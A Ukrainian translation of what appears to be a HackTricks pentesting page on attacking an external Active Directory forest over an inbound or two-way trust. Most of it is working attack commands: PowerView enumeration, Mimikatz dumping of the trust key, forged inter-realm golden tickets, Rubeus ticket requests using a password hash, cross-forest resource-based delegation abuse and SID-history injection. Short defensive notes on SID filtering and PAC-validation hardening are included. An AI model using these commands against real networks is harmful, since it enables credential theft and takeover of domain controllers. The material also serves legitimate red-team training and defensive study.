# <span class="translation-source-anchor" id="external-forest-domain---oneway-inbound-or-bidirectional"></span>Зовнішній лісовий домен — односторонній (вхідний) або двосторонній

{{#include ../../banners/hacktricks-training.md}}

У цьому сценарії зовнішній домен довіряє вам (або ви довіряєте один одному), тож ви можете отримати певний доступ до нього.

## <span class="translation-source-anchor" id="enumeration"></span>Розвідка

Перш за все, потрібно **перерахувати** **довіру**:

```bash
Get-DomainTrust
SourceName      : a.domain.local   --> Current domain
TargetName      : domain.external  --> Destination domain
TrustType       : WINDOWS-ACTIVE_DIRECTORY
TrustAttributes :
TrustDirection  : Inbound          --> Inboud trust
WhenCreated     : 2/19/2021 10:50:56 PM
WhenChanged     : 2/19/2021 10:50:56 PM

# Get name of DC of the other domain
Get-DomainComputer -Domain domain.external -Properties DNSHostName
dnshostname
-----------
dc.domain.external

# Groups that contain users outside of its domain and return its members
Get-DomainForeignGroupMember -Domain domain.external
GroupDomain             : domain.external
GroupName               : Administrators
GroupDistinguishedName  : CN=Administrators,CN=Builtin,DC=domain,DC=external
MemberDomain            : domain.external
MemberName              : S-1-5-21-3263068140-2042698922-2891547269-1133
MemberDistinguishedName : CN=S-1-5-21-3263068140-2042698922-2891547269-1133,CN=ForeignSecurityPrincipals,DC=domain,
                          DC=external

# Get name of the principal in the current domain member of the cross-domain group
ConvertFrom-SID S-1-5-21-3263068140-2042698922-2891547269-1133
DEV\External Admins

# Get members of the cros-domain group
Get-DomainGroupMember -Identity "External Admins" | select MemberName
MemberName
----------
crossuser

# Lets list groups members
## Check how the "External Admins" is part of the Administrators group in that DC
Get-NetLocalGroupMember -ComputerName dc.domain.external
ComputerName : dc.domain.external
GroupName    : Administrators
MemberName   : SUB\External Admins
SID          : S-1-5-21-3263068140-2042698922-2891547269-1133
IsGroup      : True
IsDomain     : True

# You may also enumerate where foreign groups and/or users have been assigned
# local admin access via Restricted Group by enumerating the GPOs in the foreign domain.

# Additional trust hygiene checks (AD RSAT / AD module)
Get-ADTrust -Identity domain.external -Properties SelectiveAuthentication,SIDFilteringQuarantined,SIDFilteringForestAware,TGTDelegation,ForestTransitive
```

> `SelectiveAuthentication`/`SIDFiltering*` дають змогу швидко з’ясувати, чи ймовірно спрацюють шляхи зловживання довірою між лісами (RBCD, SIDHistory) без додаткових передумов.<sup>[[2]](#references)</sup>

Під час попереднього перерахування виявлено, що користувач **`crossuser`** входить до групи **`External Admins`** , яка має **права адміністратора** на **контролері домену зовнішнього домену**.

## <span class="translation-source-anchor" id="initial-access"></span>Початковий доступ

Якщо вам **не вдалося** знайти **особливих** прав доступу вашого користувача в іншому домені, ви все ще можете повернутися до методології AD і спробувати **підвищити привілеї від непривілейованого користувача** (наприклад, за допомогою Kerberoasting):

Щоб **перерахувати** **інший домен** , можна скористатися **функціями Powerview** із параметром `-Domain`, як-от:

```bash
Get-DomainUser -SPN -Domain domain_name.local | select SamAccountName
```


{{#ref}}
./
{{#endref}}

## <span class="translation-source-anchor" id="impersonation"></span>Імперсонація

### <span class="translation-source-anchor" id="logging-in"></span>Вхід у систему

Використовуючи звичайний спосіб із обліковими даними користувача, який має доступ до зовнішнього домену, ви маєте отримати доступ до:

```bash
Enter-PSSession -ComputerName dc.external_domain.local -Credential domain\administrator
```

### <span class="translation-source-anchor" id="sid-history-abuse"></span>Зловживання історією SID

Ви також можете зловживати [**історією SID**](sid-history-injection.md) у межах довіри між лісами.

Якщо користувача перенесено **з одного лісу до іншого** , а **фільтрацію SID не ввімкнено**, стає можливим **додати SID з іншого лісу**, і цей **SID** буде **додано** до **токена користувача** під час автентифікації **через довірчі відносини**.

> [!WARNING]
> Нагадаємо: ключ підпису можна отримати за допомогою
>
> ```bash
> Invoke-Mimikatz -Command '"lsadump::trust /patch"' -ComputerName dc.domain.local
> ```

Ви можете **підписати** **TGT, що видає себе за** користувача поточного домену, за допомогою **довіреного** ключа.

```bash
# Get a TGT for the cross-domain privileged user to the other domain
Invoke-Mimikatz -Command '"kerberos::golden /user:<username> /domain:<current domain> /SID:<current domain SID> /rc4:<trusted key> /target:<external.domain> /ticket:C:\path\save\ticket.kirbi"'

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:C:\path\save\ticket.kirbi /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="full-way-impersonating-the-user"></span>Повний спосіб імперсонації користувача

```bash
# Get a TGT of the user with cross-domain permissions
Rubeus.exe asktgt /user:crossuser /domain:sub.domain.local /aes256:70a673fa756d60241bd74ca64498701dbb0ef9c5fa3a93fe4918910691647d80 /opsec /nowrap

# Get a TGT from the current domain for the target domain for the user
Rubeus.exe asktgs /service:krbtgt/domain.external /domain:sub.domain.local /dc:dc.sub.domain.local /ticket:doIFdD[...snip...]MuSU8= /nowrap

# Use this inter-realm TGT to request a TGS in the target domain to access the CIFS service of the DC
## We are asking to access CIFS of the external DC because in the enumeration we show the group was part of the local administrators group
Rubeus.exe asktgs /service:cifs/dc.domain.external /domain:dc.domain.external /dc:dc.domain.external /ticket:doIFMT[...snip...]5BTA== /nowrap

# Now you have a TGS to access the CIFS service of the domain controller
```

### <span class="translation-source-anchor" id="cross-forest-rbcd-when-you-control-a-machine-account-in-the-trusting-forest-no-sid-filtering--selective-auth"></span>RBCD між лісами, якщо ви контролюєте обліковий запис комп’ютера в довіряючому лісі (без фільтрації SID / вибіркової автентифікації)

Якщо ваш зовнішній принципал безпеки (FSP) входить до групи, яка може записувати об’єкти комп’ютерів у довіряючому лісі (наприклад, `Account Operators` або спеціальна група підготовки ресурсів), ви можете налаштувати **делегування з обмеженням на основі ресурсів** на цільовому хості цього лісу й імперсонувати будь-якого користувача в ньому:

```bash
# 1) From the trusted domain, create or compromise a machine account (MYLAB$) you control
# 2) In the trusting forest (domain.external), set msDS-AllowedToAct on the target host for that account
Set-ADComputer -Identity victim-host$ -PrincipalsAllowedToDelegateToAccount MYLAB$
# or with PowerView
Set-DomainObject victim-host$ -Set @{'msds-allowedtoactonbehalfofotheridentity'=$sidbytes_of_MYLAB}

# 3) Use the inter-forest TGT to perform S4U to victim-host$ and get a CIFS ticket as DA of the trusting forest
Rubeus.exe s4u /ticket:interrealm_tgt.kirbi /impersonate:EXTERNAL\Administrator /target:victim-host.domain.external /protocol:rpc
```

Це працює лише тоді, коли **SelectiveAuthentication вимкнено** , а **фільтрація SID** не відкидає SID, який ви контролюєте. Це швидкий шлях горизонтального переміщення, що дає змогу не підробляти SIDHistory; його часто не помічають під час перевірки довірчих відносин.<sup>[[2]](#references)</sup>

### <span class="translation-source-anchor" id="pac-validation-hardening"></span>Посилення перевірки PAC

Оновлення перевірки підпису PAC для **CVE-2024-26248**/**CVE-2024-29056** запроваджують обов’язкову перевірку підпису для квитків між лісами. У **режимі сумісності** підроблені міжлісові шляхи PAC/SIDHistory/S4U можуть і далі працювати на неоновлених контролерах домену. У **режимі примусового застосування** непідписані або змінені дані PAC, що проходять через довірчі відносини між лісами, відхиляються, якщо у вас також немає ключа довірчих відносин цільового лісу. Перевизначення в реєстрі (`PacSignatureValidationLevel`, `CrossDomainFilteringLevel`) можуть послабити цей захист, поки вони доступні.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Джерела

- [1] [Microsoft KB5037754 — зміни перевірки PAC для CVE-2024-26248 і CVE-2024-29056](https://support.microsoft.com/en-au/topic/how-to-manage-pac-validation-changes-related-to-cve-2024-26248-and-cve-2024-29056-6e661d4f-799a-4217-b948-be0a1943fef1)
- [2] [Специфікація MS-PAC — подробиці фільтрації SID і перетворення тверджень](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-pac/55fc19f2-55ba-4251-8a6a-103dd7c66280)

{{#include ../../banners/hacktricks-training.md}}
